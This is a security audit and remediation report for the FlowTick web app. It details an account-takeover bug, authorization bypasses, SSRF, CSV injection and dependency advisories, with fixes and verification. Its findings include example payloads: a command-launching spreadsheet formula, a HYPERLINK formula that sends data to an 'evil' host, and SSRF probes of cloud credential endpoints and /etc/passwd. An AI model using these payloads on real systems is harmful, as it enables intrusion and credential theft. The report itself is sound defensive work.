# FlowTick — Security Audit & SBOM Analysis

**Date:** 2026-07-28  **Audited commit:** `78e742c` (main, clean tree)
**STATUS: ALL 20 FINDINGS REMEDIATED** on branch `security/audit-remediation-2026-07`
(commits `d523057`, `f84a91f`, `a58d4e9`, `ab2aacf`). See "Remediation record" at
the end for what shipped, what was verified live, and the one documented exception.
**Scope:** whole application — `apps/api`, `apps/web`, `packages/shared`, `packages/db`, `deploy/`, CI, dependency tree (580 packages / 160 production).
**Method:** manual source review of every auth, authorization, injection, and data-flow path + `pnpm audit` dependency analysis. No exploits were executed against production.

---

## Executive summary

| Severity | Count | Headline |
|---|---|---|
| **Critical** | 1 | Account takeover via email-collision fallback in the login path |
| **High** | 3 | Project-task authorization bypass; mass task theft via batch move; unrestricted SSRF |
| **Medium** | 9 | Unverified-email invite hijack, CSV injection, no security headers, plaintext prod secrets, plaintext OAuth tokens, non-expiring unsubscribe tokens, vulnerable `react-router-dom`, root container, unencrypted DB transport |
| **Low** | 7 | Cross-project dependency delete, ungated stats refresh, dev JWT secret default, cosmetic app-lock, dev-only dependency CVEs |

The architecture is genuinely good: `scopedDb` + SQL-level visibility conditions, Zod on every payload, parameterized Drizzle everywhere (zero raw SQL), a correct SSE ticket design, HTML-escaped email templates, and no XSS sinks in the React tree. **Every finding below is a gap in an otherwise sound model — not a systemic failure.** Two of them (C-1 and H-1) are exploitable today by an ordinary authenticated user.

---

# CRITICAL

## C-1 — Authentication bypass / account takeover via email-collision fallback

**File:** [packages/db/src/bootstrap.ts:43-69](packages/db/src/bootstrap.ts#L43) (`upsertUserFromClaims`)
**Category:** `authentication_bypass` / broken identity binding  **Confidence:** high

```ts
const rows = await db.insert(users)
  .values({ id: claims.sub, email, displayName: claims.name ?? null })
  .onConflictDoUpdate({ target: users.id, set: { email, ... } })
  .returning();
...
} catch (err) {
  if (isEmailUniqueViolation(err)) {
    const existing = await findUserByEmail(db, email);
    if (existing) return existing;      // <-- returns SOMEONE ELSE'S user row
  }
  throw err;
}
```

The conflict target is `users.id` (= the Cognito `sub`). A token bearing a **new `sub` with an email that already exists** does not hit the `id` conflict — it hits the *other* unique constraint, `users_email_unique`. The catch block then looks the row up **by email** and returns it. `authMiddleware` does `c.set('user', user)`, so the request — and every subsequent request from that identity — executes as the **existing** user.

There is no check that `existing.id === claims.sub`.

**Exploit scenario.** Cognito user pools do not enforce email uniqueness unless an email *alias* is configured, and federated/second-IdP identities produce distinct `sub`s for the same address. An attacker who can obtain any ID token whose `email` claim equals a victim's FlowTick email (self-signup in the pool, a second federated IdP, an Entra guest invite, or an admin-created user) logs in once and is silently handed the victim's user row: their workspaces, their memberships, their personal lists, their tasks. Full account takeover with no password involved.

**Why the current code exists:** it is a genuine fix for a concurrent-first-login race (two parallel inserts for the *same* sub). That race is real; the fallback is just too permissive.

**Fix.**
```ts
if (isEmailUniqueViolation(err)) {
  const existing = await findUserByEmail(db, email);
  if (existing && existing.id === claims.sub) return existing;   // same-sub race: safe
  throw new IdentityConflictError(                               // different sub: refuse
    'Email already bound to a different identity');
}
```
Map `IdentityConflictError` to a `409`/`403` envelope in `onError`, and log it — a hit is either a misconfigured pool or an attack. Add a regression test: two distinct subs, one email → second login must fail, not inherit.

**Effort:** ~1 hour including tests. **Ship first.**

---

# HIGH

## H-1 — Any project member can edit, complete, or delete *any* task in the project

**Files:** [apps/api/src/routes/tasks.ts:40-45](apps/api/src/routes/tasks.ts#L40), [packages/db/src/tasks/taskRepo.ts:131-135](packages/db/src/tasks/taskRepo.ts#L131)
**Category:** `broken_access_control` (IDOR / missing function-level authz)  **Confidence:** high

The permission model says editing a project task requires **assignee ∨ creator ∨ lead**:

```ts
'task.editInProject': {
  member: (r) => assignee(r) || creator(r),
  project_admin: (r) => assignee(r) || creator(r) || lead(r),
  global_admin: true,
}
```

`/v1/projects/:id/tasks/:taskId` correctly enforces it via `requireCan(c, 'task.editInProject', taskResource(...))`. **The `/v1/tasks/*` family does not.** Its only gate is:

```ts
function assertCanManage(c) {
  if (!can(c.get('role'), 'personal.manage', { isOwner: true })) throw 403;
}
```

`personal.manage` maps to `owner` for all three roles, and `isOwner: true` is hardcoded — so this check is a **tautology that can never fail**. The repo layer beneath it (`mustGetActive` → `activeTasksCond`) gates on **visibility only**: workspace + (own list ∨ *any project I am a member of*).

Net effect — a plain `member` of a project can call, against a teammate's task they neither created nor are assigned:

| Endpoint | Effect |
|---|---|
| `PATCH /v1/tasks/:id` | rewrite title, description, priority, due/start dates, status, recurrence, sort order |
| `DELETE /v1/tasks/:id` | soft-delete it **and cascade-delete all its subtasks** |
| `POST /v1/tasks/:id/complete` \| `/wontdo` \| `/restart` | force status transitions |
| `POST /v1/tasks/:id/reorder` | reposition it on the board |

**Fix.** Route every `/v1/tasks/:id` mutation through the same project-aware check the board routes use. Cleanest: push the check into `taskRepo` so it cannot be forgotten again — after `mustGetActive(id)`, if `row.projectId` is set, resolve `{isAssignee, isCreator, isProjectLead}` and require `can(role, 'task.editInProject', …)`; if `row.listId` is set, ownership is already enforced by `inOwnListCond`. Then delete the dead `assertCanManage` helpers in `tasks.ts`, `organize.ts`, `dataFeatures.ts`, and `schedule.ts` (all four are the same tautology) so they stop reading as protection.

---

## H-2 — Mass project-task theft via `POST /v1/tasks/batch { op: "move" }`

**File:** [packages/db/src/tasks/taskRepo.ts:854-902](packages/db/src/tasks/taskRepo.ts#L854)
**Category:** `broken_access_control` / data exfiltration + destruction  **Confidence:** high

Same root cause as H-1 but materially worse, so it is tracked separately:

```ts
const rows = await db.select().from(tasks).where(and(inArray(tasks.id, input.ids), active()));
...
case 'move': {
  const list = await ownedList(input.listId);
  for (const row of rows) await updateRow(row.id, { listId: list.id, projectId: null });
}
```

`active()` is visibility-only, and `ownedList` merely confirms the *destination* belongs to the caller. `batchTaskInput` accepts **up to 200 ids per call**.

**Exploit scenario.** A member of a shared project enumerates task ids from `GET /v1/projects/:id/board` (legitimately visible to them), then `POST /v1/tasks/batch {"op":"move","ids":[…200…],"listId":"<my personal list>"}`. Every one of those tasks gets `projectId = null` and `listId = <attacker's private list>`. Because personal-list tasks are owner-only, the tasks **vanish from the project for everyone including the lead and global admins**, and are now readable and editable exclusively by the attacker. Repeat to drain the whole project. `PATCH /v1/tasks/:id` with `listId` does the same thing one task at a time ([taskRepo.ts:672-677](packages/db/src/tasks/taskRepo.ts#L672)).

The `global_admin` case is even broader — `inVisibleProjectCond` short-circuits to `isNotNull(tasks.projectId)`, so a global admin can drain *every project in the workspace* into their private list, which contradicts the stated "global admin does NOT see other users' personal data" boundary.

**Fix.** In `batch` and in `update`, reject any row where `row.projectId !== null` before a home change, unless the caller passes `task.editInProject` for that specific task. A project task leaving its project should be an explicit, lead-gated operation (or forbidden outright) — not a side effect of a personal "move to list" bulk action.

---

## H-3 — Unrestricted server-side request forgery via iCal subscription URL

**Files:** [apps/api/src/routes/notify/calendarSubs.ts:47-55](apps/api/src/routes/notify/calendarSubs.ts#L47), [apps/api/src/jobs/notifyJobs.ts:219-236](apps/api/src/jobs/notifyJobs.ts#L219), [packages/shared/src/notify.ts:205-207](packages/shared/src/notify.ts#L205)
**Category:** `ssrf`  **Confidence:** high

```ts
export const createCalendarSubscriptionInput = z.object({ icalUrl: z.url() });
...
const res = await fetchImpl(sub.icalUrl, { signal: AbortSignal.timeout(FETCH_TIMEOUT_MS) });
```

`z.url()` validates *parseability*, not scheme or destination. Any authenticated workspace member supplies an arbitrary URL; the server fetches it **immediately on create** and then **every hour** from the cron job. There is no scheme allowlist, no private-IP/link-local block, no DNS-rebinding guard, and no redirect cap (`fetch` follows up to 20 redirects by default, so an allowlist on the *initial* host alone would not be enough).

**Exploit scenario.** On ECS Fargate in a public subnet:
- `http://169.254.170.2/v2/credentials/…` — ECS task-role credential endpoint.
- `http://169.254.169.254/latest/meta-data/…` — instance metadata.
- `http://localhost:8080/…`, internal ALBs, RDS-adjacent admin UIs, anything reachable from the task's security group — the VPC's entire internal HTTP surface, reached from a trusted position.

Exfiltration is semi-blind but real: `parseIcsToEvents` writes matched content into `cached_events`, which the attacker reads back via `GET /v1/calendar-subscriptions/:id/events`, and `last_error` reflects `HTTP <status>` and connection errors — enough for reliable internal port and host enumeration.

**Fix.**
1. Tighten the schema: `z.url().refine(u => /^https?:$/.test(new URL(u).protocol))` — prefer `https:` only.
2. Add a fetch guard used by both the route and the cron: resolve the hostname (`dns.lookup`, all records) and reject loopback, link-local `169.254.0.0/16`, `127.0.0.0/8`, `10/8`, `172.16/12`, `192.168/16`, `::1`, `fc00::/7`, and `.internal`/`.local` names.
3. `redirect: 'manual'` and re-validate every hop (max 2–3), so rebinding and redirect-to-metadata both fail.
4. Cap the response body (e.g. 2 MB) before parsing.
5. Belt-and-braces at the infra layer: set `ECS_AWSVPC_BLOCK_IMDS` / rely on Fargate's IMDS isolation, and confirm the task role grants nothing beyond the cross-account SES assume-role.

---

# MEDIUM

## M-1 — `email_verified` is never checked → invite hijacking

**Files:** [apps/api/src/auth/verifier.ts:51-64](apps/api/src/auth/verifier.ts#L51), [packages/db/src/bootstrap.ts:75-97](packages/db/src/bootstrap.ts#L75)
**Category:** `authentication` / authorization

`CognitoVerifier.verify` reads `email` from the ID token and never inspects `email_verified`. `acceptOpenInvites` then matches open invites **by email across every workspace** and auto-creates the membership on the next authenticated request. If the pool permits self-signup, or a federated IdP passes an unverified address, an attacker who guesses or learns a pending invitee's address joins that workspace at the invited role. This compounds C-1.

**Fix.** In `CognitoVerifier.verify`, require `payload.email_verified === true` and throw otherwise (401). Additionally scope invites: they are currently matched globally by email — that is correct behaviour, but log each acceptance to the activity feed so a hijack is visible.

## M-2 — CSV formula injection in `GET /v1/export?format=csv`

**Files:** [apps/api/src/notify/csv.ts:6-9](apps/api/src/notify/csv.ts#L6), [apps/api/src/routes/notify/exportImport.ts:74-86](apps/api/src/routes/notify/exportImport.ts#L74)
**Category:** `csv_injection`

`csvEscape` handles RFC-4180 quoting but not spreadsheet formula prefixes. Task titles, descriptions, list names, and tags are all attacker-influenced (any project collaborator can create a task). A title of `=cmd|'/c calc'!A0` or `=HYPERLINK("https://evil/?d="&A1,"Click")` executes or exfiltrates when the victim opens `flowtick-export.csv` in Excel/Sheets/LibreOffice.

**Fix.** In `csvEscape`, prefix a single quote (or `\t`) when the value starts with `=`, `+`, `-`, `@`, `\t`, or `\r`, then apply the existing quoting.

## M-3 — No HTTP security headers; ID token in `localStorage`

**Files:** [apps/api/src/app.ts](apps/api/src/app.ts), [apps/api/src/static.ts:22-31](apps/api/src/static.ts#L22), [apps/web/src/auth/OidcAuth.ts:28](apps/web/src/auth/OidcAuth.ts#L28)
**Category:** `security_misconfiguration` / defense in depth

The app sets **no** `Content-Security-Policy`, `X-Frame-Options`/`frame-ancestors`, `X-Content-Type-Options`, `Referrer-Policy`, or `Strict-Transport-Security`. The Cognito ID token lives in `localStorage` (`WebStorageStateStore`), so it is readable by any script in the origin. There is no XSS sink in the current React tree — but headers are precisely the control that limits the blast radius of a future one, or of a compromised npm dependency in the frontend bundle. Absent `frame-ancestors`, the SPA is also framable.

**Fix.** Add `hono/secure-headers` in `createApp` before the static mount:
```ts
app.use('*', secureHeaders({
  contentSecurityPolicy: {
    defaultSrc: ["'self'"], scriptSrc: ["'self'"], styleSrc: ["'self'", "'unsafe-inline'"],
    imgSrc: ["'self'", 'data:'], connectSrc: ["'self'", 'https://cognito-idp.*.amazonaws.com'],
    frameAncestors: ["'none'"], baseUri: ["'self'"], objectSrc: ["'none'"],
  },
  strictTransportSecurity: 'max-age=31536000; includeSubDomains',
  xContentTypeOptions: 'nosniff', referrerPolicy: 'strict-origin-when-cross-origin',
}));
```
The one inline `<script>` in `apps/web/index.html` (pre-paint theme) needs a nonce or hash, or move it into the bundle. Longer term, migrate token storage to an httpOnly refresh cookie with an in-memory access token.

## M-4 — Production secrets injected as plaintext ECS task-definition environment variables

**File:** [deploy/deploy.sh:46-52](deploy/deploy.sh#L46)
```bash
ENV_JSON=$(grep -v '^\s*#' "$ENV_FILE" | grep '=' | jq -Rn '[inputs | … | {name: .[0], value: …}]')
PRIMARY_CONTAINER=$(jq -n … '{image: $image, containerPort: $port, environment: $env}')
```
Every value in `deploy/.env.prod` — `DATABASE_URL` (with the DB password), `UNSUBSCRIBE_SECRET`, `GOOGLE_CLIENT_SECRET`, `MS_CLIENT_SECRET`, `VAPID_PRIVATE_KEY` — is written into the task definition in cleartext. Anyone with `ecs:DescribeTaskDefinition` (a common read-only grant) or CloudTrail/console access can read them, and every revision retains them forever.

Good news: `deploy/.env.prod` **is** gitignored (`.gitignore:9`) and has never been committed — verified against full history.

**Fix.** Move sensitive keys to Secrets Manager / SSM Parameter Store and reference them via the task definition's `secrets` block (`valueFrom`), leaving only non-sensitive config in `environment`. `DB_SECRET_ARN` already proves the pattern works here — extend it to the rest. Grant the execution role `secretsmanager:GetSecretValue` on just those ARNs.

## M-5 — Calendar OAuth access/refresh tokens stored in plaintext

**File:** [packages/db/src/schema.ts:703-704](packages/db/src/schema.ts#L703)
```ts
accessToken: text('access_token').notNull(),
refreshToken: text('refresh_token'),
```
A refresh token is a long-lived credential to the user's Google/Microsoft calendar. Any read access to the database (a SQL injection elsewhere, a leaked snapshot, an over-broad support query, a stale RDS backup) yields durable third-party account access. Note the *effective* protection today is weaker than "encryption at rest" — RDS encryption protects the disk, not a `SELECT`.

**Fix.** Envelope-encrypt both columns with an app-held key (AES-256-GCM, key from Secrets Manager/KMS) in `calendarAccountsRepo`, so plaintext never lands in a row, a backup, or a log. Add a migration that re-encrypts existing rows.

## M-6 — Unsubscribe tokens never expire, and a `GET` mutates state

**Files:** [apps/api/src/notify/unsubscribeToken.ts:54-93](apps/api/src/notify/unsubscribeToken.ts#L54), [apps/api/src/routes/notify/unsubscribe.ts:42-63](apps/api/src/routes/notify/unsubscribe.ts#L42)

The HMAC construction itself is correct (SHA-256 + `timingSafeEqual`, category allowlisted, fails closed when unconfigured). Two weaknesses:
1. **No `exp` and no nonce** in the payload — `{u, c}` only. A token leaked from an email archive, a forwarded message, or a mail-gateway log stays valid forever, and rotating `UNSUBSCRIBE_SECRET` is the only revocation mechanism.
2. **`GET` performs a write.** Outlook Safe Links, Gmail image proxies, corporate mail scanners, and browser prefetch all fetch link targets — silently disabling users' notifications. This is a correctness bug as much as a security one, and it is likely already happening in production.

**Fix.** Add `exp` (e.g. 30 days) to the signed payload and verify it. Make the `GET` render a confirmation page with a POST form (or a one-time `POST /v1/notify/unsubscribe` behind the same token), so scanners cannot flip prefs. Keep the "already unsubscribed" path idempotent.

## M-7 — `react-router-dom@6.30.4` — open redirect leading to XSS

**Advisory:** GHSA-jjmj-jmhj-qwj2 (moderate) + GHSA-wrjc-x8rr-h8h6, GHSA-337j-9hxr-rhxg
**Path:** `apps/web > react-router-dom@6.30.4` → `react-router@6.30.4`. Patched in `6.30.5` / `7.18.0`.

This is a **runtime frontend dependency** shipped to every user. Practical exploitability in FlowTick today is limited — I found no `navigate()` or `<Link to=…>` fed from `location.search`/user data (all navigations build fixed paths from ids) — but the advisory class is redirect → `javascript:` URL → XSS, and combined with M-3 (no CSP) and a token in `localStorage`, a future user-controlled navigation makes this directly account-compromising.

**Fix.** `pnpm --filter web up react-router-dom@^6.30.5` (patch-level, no API change). Verify routing tests still pass.

## M-8 — Container runs as root

**File:** `Dockerfile` (runtime stage, lines 39-50) — no `USER` directive.
The Node process runs as uid 0 inside the task. Any RCE — including one chained from H-3 — starts with root in the container, making escape and tampering with the mounted `/app/public` bundle trivial.

**Fix.**
```dockerfile
RUN groupadd -r app && useradd -r -g app app && chown -R app:app /app
USER app
```
Port 8080 is unprivileged, so nothing else changes.

## M-9 — No TLS enforced on the Postgres connection

**File:** [packages/db/src/client.ts:32-40](packages/db/src/client.ts#L32)
`createSql` passes no `ssl` option; `postgres.js` defaults to **no TLS** unless `sslmode=` is in the URL. If `deploy/.env.prod`'s `DATABASE_URL` omits it, the app↔RDS session — including the password during startup and every row of user data — crosses the VPC in cleartext.

**Fix.** Set `ssl: 'require'` (or `{ rejectUnauthorized: true, ca: <rds-ca-bundle> }` for full verification) in `createSql` when not connecting to `localhost`, and add `?sslmode=require` to the documented `DATABASE_URL` in `deploy/.env.prod.example`. Verify with `SELECT ssl FROM pg_stat_ssl WHERE pid = pg_backend_pid();`.

---

# LOW

## L-1 — Cross-project dependency deletion
[apps/api/src/routes/projects/collab.ts:258-263](apps/api/src/routes/projects/collab.ts#L258). `dependencies.remove(predecessorId, successorId)` is not validated against the path project. A member of project A can pass A's id in the path but task ids from project B and delete B's dependency edge. Low impact (one informational connector), trivial fix: verify both tasks belong to `ctx.project.id` first — the sibling `POST` handler already does exactly this.

## L-2 — `POST /v1/stats/refresh` has no permission gate
[apps/api/src/routes/stats.ts:78](apps/api/src/routes/stats.ts#L78). Any `member` triggers a workspace-wide rollup recompute. The advisory lock prevents pile-up, so impact is minor. Gate behind `workspace.manageSettings` or leave to the scheduler.

## L-3 — Hardcoded `DEFAULT_DEV_JWT_SECRET` fallback
[apps/api/src/env.ts:136](apps/api/src/env.ts#L136). `devJwtSecret: env.DEV_JWT_SECRET ?? DEFAULT_DEV_JWT_SECRET` — a compiled-in constant that mints valid HS256 tokens for any email. Correctly neutered in production (boot hard-fails without Cognito, and `/v1/dev/login` is never registered), so this is defense-in-depth only. Consider generating a random secret per process when `DEV_JWT_SECRET` is unset, so a dev instance exposed on a LAN isn't trivially forgeable.

## L-4 — "App Lock" PIN is cosmetic but presented as security
[apps/web/src/features/settings/appLock.ts](apps/web/src/features/settings/appLock.ts). Single-round SHA-256 (brute-forceable for a 4-digit PIN in microseconds), plus a non-cryptographic `Math.imul` fallback in insecure contexts, all client-side in `localStorage`. The file's own header says so. Not a vulnerability — but the Settings UI should say "screen lock (convenience only — not a security boundary)" so nobody relies on it.

## L-5 — `@hono/node-server@1.19.14` — path traversal in `serve-static` via `%5C`
GHSA-frvp-7c67-39w9 (moderate), patched in `2.0.5`. FlowTick uses `serveStatic` in [static.ts:22](apps/api/src/static.ts#L22). **Windows-only**, so production (Linux container) is unaffected — but this project has a documented Windows development history and the local API serves the same static root. Upgrade path is a major version (`1.x → 2.x`); schedule it rather than rushing it.

## L-6 — `postcss@8.5.16` — path traversal via `sourceMappingURL` (HIGH, build-time only)
GHSA-r28c-9q8g-f849, patched in `8.5.18`. Reached through `tailwindcss`, `autoprefixer`, `vite`, and `vitest`. Not in any shipped artifact; exploitable only by processing a hostile CSS file during a build. Low real risk, trivial to fix — `pnpm up postcss@^8.5.18 -r`.

## L-7 — Dev-only transitive CVEs
- `esbuild@0.25.12` via `drizzle-kit > @esbuild-kit/*` — GHSA-67mh-4wv8-2f99, dev-server SOP bypass. Dev-only; the vulnerable copy is a nested legacy dependency of `drizzle-kit`, not the `esbuild@0.28.1` used for the API bundle.
- `brace-expansion` (2 HIGH advisories, both DoS) via `eslint`/`typescript-eslint` only. Lint-time; no runtime exposure.

---

# SBOM analysis

**Inventory:** 580 total packages — **160 production**, 410 dev, 140 optional. Generated from `pnpm ls -r --prod --depth=Infinity`; full package list preserved in the audit run.

**`pnpm audit` result:** 0 critical, **3 high**, **5 moderate**, 0 low.

| Package | Installed | Severity | Advisory | Reachable at runtime? | Action |
|---|---|---|---|---|---|
| `react-router-dom` / `react-router` | 6.30.4 | Moderate ×3 | GHSA-jjmj-jmhj-qwj2 (open redirect → XSS), GHSA-wrjc-x8rr-h8h6, GHSA-337j-9hxr-rhxg | **Yes** — shipped in the web bundle | **Upgrade to `^6.30.5`** (M-7) |
| `@hono/node-server` | 1.19.14 | Moderate | GHSA-frvp-7c67-39w9 (`serve-static` `%5C` traversal) | Yes, but Windows-only | Plan `2.x` upgrade (L-5) |
| `postcss` | 8.5.16 | **High** | GHSA-r28c-9q8g-f849 (source-map path traversal) | No — build-time | `pnpm up postcss@^8.5.18 -r` (L-6) |
| `brace-expansion` | <1.1.16 / <=5.0.7 | **High** ×2 | GHSA-3jxr-9vmj-r5cp, GHSA-mh99-v99m-4gvg (DoS) | No — eslint only | Refresh lockfile; no runtime exposure |
| `esbuild` (nested) | 0.25.12 | Moderate | GHSA-67mh-4wv8-2f99 | No — `drizzle-kit` dev tooling | Track `drizzle-kit`; low priority |

**Supply-chain posture — the good parts.** The dependency policy in `CLAUDE.md` is visibly working: `pnpm-lock.yaml` is committed and CI uses `--frozen-lockfile`; `minimumReleaseAgeExclude` in `pnpm-workspace.yaml` shows an active *minimum release age* cooldown (a strong defence against the npm-compromise pattern of the last two years); `allowBuilds` is an explicit allowlist, so arbitrary postinstall scripts are blocked by default; the runtime AWS SDK surface is deliberately scoped to two documented carve-outs; and CI deploy uses OIDC rather than stored AWS keys.

**Supply-chain gaps.**
1. **No `pnpm audit` gate in CI** — `.github/workflows/ci.yml` runs lint/typecheck/test/build but never checks advisories, so all eight findings above accumulated silently. Add `pnpm audit --audit-level=high --prod` as a step (start with `continue-on-error: true`, then enforce).
2. **No generated SBOM artifact.** Add `@cyclonedx/cyclonedx-npm` (or `cdxgen`) to produce `sbom.json` per build and attach it to the ECR image, so a future advisory can be answered with "was this version ever deployed?" in seconds.
3. **No container image scanning.** Enable ECR enhanced scanning (Inspector) on the `flowtick` repository — it covers the `node:22-slim` OS layer, which nothing in `pnpm audit` sees.
4. **Frontend bundle weight.** `recharts@3.9.2` pulls in `@reduxjs/toolkit`, `react-redux`, `redux`, `immer`, and the whole `victory-vendor` d3 stack (~25 packages) for charts alone — worth revisiting for attack-surface as much as bundle size.

---

# Verified-clean areas

Recording these so a future audit doesn't re-derive them:

- **SQL injection: none.** Zero occurrences of `sql.unsafe`, `sql.raw`, or string-built queries anywhere outside `packages/db`; all Drizzle queries are parameterized. `escapeLike` correctly neutralizes `\`, `%`, `_` in search patterns.
- **XSS: no sinks.** No `dangerouslySetInnerHTML`, `innerHTML`, `eval`, `new Function`, or `document.write` in the entire codebase. Email templates escape every interpolated value (`esc()` in `emailTemplates.ts`); the unsubscribe page interpolates only server-controlled literals.
- **Command injection: none.** `child_process` appears only in `scripts/dev.mjs` and `scripts/vitest-guard.mjs`, both with static arguments.
- **Multi-tenancy:** `workspaceGate` fails closed on malformed and non-member workspace ids alike (403, no oracle); `scopedDb` forces `workspace_id`/`owner_user_id` on every write rather than trusting the caller; ESLint blocks raw client imports from `apps/`.
- **SSE:** tickets are 24 bytes from `randomBytes`, base64url, single-use (deleted before validity is even checked), 30s TTL, and bound to `{userId, workspaceId}` — a correct design for the "EventSource can't send headers" problem. OAuth `state` uses the identical pattern.
- **Error handling:** every non-2xx uses the `{error:{code,message}}` envelope; stack traces and PG internals are never leaked (the `22P02` handler is a nice touch); `console.error` logs errors, not secrets.
- **Secrets in git:** `deploy/.env.prod` is gitignored and has never appeared in history (`git log --all` confirms).
- **Password/crypto handling:** `timingSafeEqual` used for HMAC comparison; no weak ciphers; no custom crypto in the auth path.

---

# Remediation plan

Sequenced by risk-per-hour of work. Ordering matters: C-1 and H-1/H-2 are exploitable by an existing authenticated user today.

### Wave 1 — this week (~1 day total)
| # | Item | Effort | Notes |
|---|---|---|---|
| 1 | **C-1** identity-binding fix + `IdentityConflictError` + regression test | 1h | Highest risk, smallest diff |
| 2 | **M-1** require `email_verified` in `CognitoVerifier` | 30m | Same threat chain as C-1 |
| 3 | **H-1** enforce `task.editInProject` in `taskRepo`; delete the four tautological `assertCanManage` helpers | 3h | Push into the repo layer, not the routes |
| 4 | **H-2** block project→personal home changes in `update` + `batch` | 2h | Same PR as H-1 |
| 5 | **M-7** `react-router-dom@^6.30.5`, **L-6** `postcss@^8.5.18` | 30m | Lockfile refresh + CI green |

Ship 1–4 as one PR ("authorization hardening") with tests that assert a non-assignee, non-creator, non-lead project member gets 403 on each of the seven affected endpoints.

### Wave 2 — next week (~1 day)
| # | Item | Effort |
|---|---|---|
| 6 | **H-3** SSRF guard: scheme allowlist + private-IP block + manual redirects + body cap, applied in both the route and the cron | 4h |
| 7 | **M-3** `secureHeaders()` + CSP; nonce the inline theme script | 2h |
| 8 | **M-2** formula-prefix escaping in `csvEscape` | 30m |
| 9 | **M-6** add `exp` to unsubscribe tokens; convert the mutation to POST-with-confirmation | 2h |

### Wave 3 — this month (infrastructure, ~1 day)
| # | Item | Effort |
|---|---|---|
| 10 | **M-4** move prod secrets to Secrets Manager `secrets:` references in the task definition | 3h |
| 11 | **M-9** enforce `ssl: 'require'` on the Postgres connection + document `sslmode=require` | 1h |
| 12 | **M-8** non-root `USER` in the Dockerfile runtime stage | 30m |
| 13 | **M-5** envelope-encrypt calendar OAuth tokens + backfill migration | 4h |

### Wave 4 — hardening backlog
| # | Item |
|---|---|
| 14 | **L-1** validate dependency task ids against the path project |
| 15 | **L-2** gate `POST /v1/stats/refresh` |
| 16 | **L-3** random per-process dev JWT secret when unset |
| 17 | **L-4** relabel App Lock in the Settings UI as convenience-only |
| 18 | **L-5** `@hono/node-server` 2.x upgrade |
| 19 | CI: `pnpm audit --audit-level=high --prod` step |
| 20 | CI: CycloneDX SBOM artifact per build; enable ECR enhanced scanning |
| 21 | Consider httpOnly-cookie token storage to retire the `localStorage` exposure entirely |

### Regression tests worth adding alongside the fixes
- Two distinct `sub`s sharing one email → the second login is rejected, not merged (C-1).
- Non-assignee/non-creator/non-lead project member → 403 on `PATCH`, `DELETE`, `complete`, `wontdo`, `restart`, `reorder`, and `batch{op:move}` for a project task (H-1, H-2).
- `icalUrl` of `http://169.254.169.254/…`, `http://127.0.0.1:8080/…`, and a public URL that 302s to a private one → all rejected (H-3).
- A task titled `=1+1` round-trips through export as `'=1+1` (M-2).
- An unsubscribe token older than `exp` → 400 (M-6).

---

# Remediation record (2026-07-28)

All 20 findings are closed on `security/audit-remediation-2026-07`, in four
commits matching the waves above. Baseline was 471 tests; the branch lands
**553 green** with typecheck, lint, build and the new production audit gate all
passing.

| # | Finding | Fix | Commit |
|---|---|---|---|
| C-1 | Account takeover via email collision | Same-sub-only fallback; different sub -> 409 + error log | `d523057` |
| H-1 | Project-task authz bypass | `mustGetWritable`/`assertWritable` in taskRepo; 4 tautological helpers deleted | `d523057` |
| H-2 | Mass task theft | Project tasks cannot be re-homed to a personal list; bulk ops skip unwritable rows | `d523057` |
| H-3 | SSRF via iCal URL | `notify/safeFetch.ts`: scheme + address allowlist, pinned connect, per-hop redirect re-validation, body cap | `f84a91f` |
| M-1 | `email_verified` unchecked | Required in `CognitoVerifier` | `d523057` |
| M-2 | CSV formula injection | `csvEscape` neutralizes `= + - @ TAB CR`; import strips the guard | `f84a91f` |
| M-3 | No security headers | `secureHeaders()` + CSP with a hash derived from the built index.html | `f84a91f` |
| M-4 | Plaintext prod secrets | deploy.sh partitions env vs Secrets Manager `valueFrom` + scoped exec-role policy | `a58d4e9` |
| M-5 | Plaintext OAuth tokens | AES-256-GCM in the repo layer, `enc:v1:` prefix so legacy rows need no backfill | `a58d4e9` |
| M-6 | Eternal unsubscribe tokens / GET mutates | Signed 30-day `exp`; GET confirms, POST writes | `f84a91f` |
| M-7 | `react-router-dom` advisory | 6.30.4 -> 7.18.1 (see exception below) | `d523057` |
| M-8 | Root container | `USER node` + `--chown` on COPYs | `a58d4e9` |
| M-9 | No DB TLS | `resolveSslOption`: remote hosts default to `require`, loopback untouched | `a58d4e9` |
| L-1 | Cross-project dependency delete | Both task ids validated against the path project | `ab2aacf` |
| L-2 | Ungated stats refresh | Requires `workspace.manageSettings` | `ab2aacf` |
| L-3 | Hardcoded dev JWT secret | Random per-process fallback | `ab2aacf` |
| L-4 | App Lock framing | Relabelled as an explicit non-boundary | `ab2aacf` |
| L-5 | `@hono/node-server` traversal | 1.19.14 -> 2.0.12 | `ab2aacf` |
| L-6 | `postcss` traversal | -> 8.5.18 | `d523057` |
| L-7 | Dev-only transitive CVEs | Covered by the advisory (non-blocking) CI audit step | `ab2aacf` |

### Verified live, not just unit-tested
Against an isolated stack (embedded Postgres + API on random ports, never
touching 8787/5433):
- An attacker `sub` presenting an existing user's email gets **409**, not that
  user's account.
- `http://169.254.169.254/...` and `file:///etc/passwd` as `icalUrl` -> **400**,
  no row created.
- All four key security headers present; in a real browser the SPA mounts, the
  hash-allowlisted theme script runs, there are zero console errors, and an
  **injected inline `<script>` does not execute**.
- A `=cmd|...` task title comes back from CSV export apostrophe-prefixed.
- `GET /v1/notify/unsubscribe` no longer mutates.

### Two bugs the tests caught that reading the code did not
Worth recording, because both are easy to reintroduce:
1. **Node skips the `lookup` hook entirely for literal IPs.** The first SSRF
   guard validated DNS answers and would have let a bare
   `http://169.254.169.254/` straight through. Literal addresses must be
   classified synchronously.
2. **`URL.hostname` keeps IPv6 brackets** (`"[::1]"`), so the loopback check
   silently failed and a v6 dev connection string would have been forced to
   TLS. The same trap applies to IPv4-mapped forms, which `new URL()`
   normalizes to hex (`[::ffff:a9fe:a9fe]`).

### The one open exception — CLOSED 2026-07-30
React 19 + react-router 8 landed, so `pnpm audit --prod` reports "No known
vulnerabilities found" and the `auditConfig.ignoreGhsas` block has been deleted
rather than left as a stale ignore. Every installed UI library already declared
React 19 support, and the migration cost exactly one type fix (the `useRef`
nullability change). Original context below.

### The former exception
`GHSA-qwww-vcr4-c8h2` (react-router, high) is recorded in
`pnpm-workspace.yaml` under `auditConfig.ignoreGhsas` with its justification.
The v6 line was never patched for the open-redirect->XSS (6.30.5 does not
exist), so v7 was the only way forward; v7 in turn carries this RSC-mode CSRF
advisory, patched only in v8, which requires React >=19.2.7. **It does not
apply here** — FlowTick is a pure SPA (`BrowserRouter`, no
`createStaticHandler`, no loaders/actions, no `@react-router/dev`), so there is
no server-side action for a CSRF to reach. It clears when the app moves to
React 19 + react-router 8, which is a framework migration to schedule on its
own merits.

### Follow-ups not in scope of this remediation
